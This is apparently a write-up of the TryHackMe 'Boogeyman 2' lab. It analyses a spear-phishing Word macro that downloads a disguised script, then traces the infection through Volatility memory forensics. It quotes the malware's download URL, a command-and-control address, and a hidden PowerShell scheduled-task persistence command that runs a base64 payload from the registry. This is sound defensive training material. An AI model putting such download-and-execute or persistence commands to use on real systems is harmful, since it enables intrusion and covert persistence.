# Boogeyman 2 Room

<img src="images/boogeyman2.png" width="40%" alt="logo">

This is a writeup for the Boogeyman 2 room which can be found on TryHackMe.

If you want to try this room for yourself here is the link: https://tryhackme.com/room/boogeyman2

This room is about spear phishing, a dangerous phishing technique used to make phishing attacks more believable. this technique is used to steal credentials or gain access to systems. 

The Boogeyman 2 room is a continuation of the Boogeyman 1 room, however you don't need to complete the previous room to understand what's happening

## Spear Phishing

This spear phishing attack starts off with an email from **westaylor23@outlook.com**, which was sent to **maxine.beck@quicklogisticsorg.onmicrosoft.com**. In the email we can see an attached file named **Resume_WesleyTaylor.doc**

![email.png](images/email.png)

I downloaded the file and checked the md5 hash:

![md5sum_hash.png](images/md5sum_hash.png)

> 52c4384a0b9e248b95804352ebec6c5b

You should never trust random documents because they have the chance to be malicious. With word documents specifically, they have the power to run **VBA** (Visual Basic for Applications) macros on peoples machines. These macros are ment to be used for automating repetitive tasks for work. However, **VBA** also has the power to run process on a users system using applications such as **cmd** and **Powershell**.

For this room I'll be using **Olevba** to search for **VBA** macros.

![olevba.png](images/olevba.png)

We can see that this document does contain a **VBA** macro. This macro starts at **C:\ProgramData\\** and downloads **update.png** from the following link:

`https://files.boogeymanisback.lol/aa2a9c53cbb80416d3b47d85538d9971/update.png`

Once the file is downloaded it gets renamed to **update.js** and is saved in **C:\ProgramData\update.js**. The macro then takes the file and runs it using **wscript.exe**. **wscript.exe** is a tool that windows uses to run scripts such as **.js** and **.vba**. However, this tool can be run without having to open command prompt or dialogue boxes, making it a great option for hiding malicious actions.

Now that we know what the Word document has done to the host machine, lets see what has actually happened on the machine. For this section I will be using **Volatility** to extract the memory.

The following result was obtained using `vol -f WKSTN-2961.raw windows.cmdline.CmdLine`

![volatility_output.png](images/volatility_output.png)

We can see here that the PID process that executed the payload is **4260** and the parent PID is **1124**, and we can also see a new file named **updater.exe** which is running in the Windows Tasks folder.

At this point it's time to look at what network connections are being made.

For the following result I used `vol -f WKSTN-2961.raw windows.netscan.NetScan`

![img.png](images/ip_address_output.png)

We can see from the following image that **128.199.95.189:8080** appears when **updater.exe** is used.

Going back to the attack, we can guess that the attacker likely tried to create a scheduled task based on what we have uncovered so far. In the memory file I tried to search for **schtask** to see what would come up, and we get this result:

![img.png](images/schtask.png)

> schtasks /Create /F /SC DAILY /ST 09:00 /TN Updater /TR 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NonI -W hidden -c \"IEX ([Text.Encoding]::UNICODE.GetString([Convert]::FromBase64String((gp HKCU:\Software\Microsoft\Windows\CurrentVersion debug).debug)))\"'

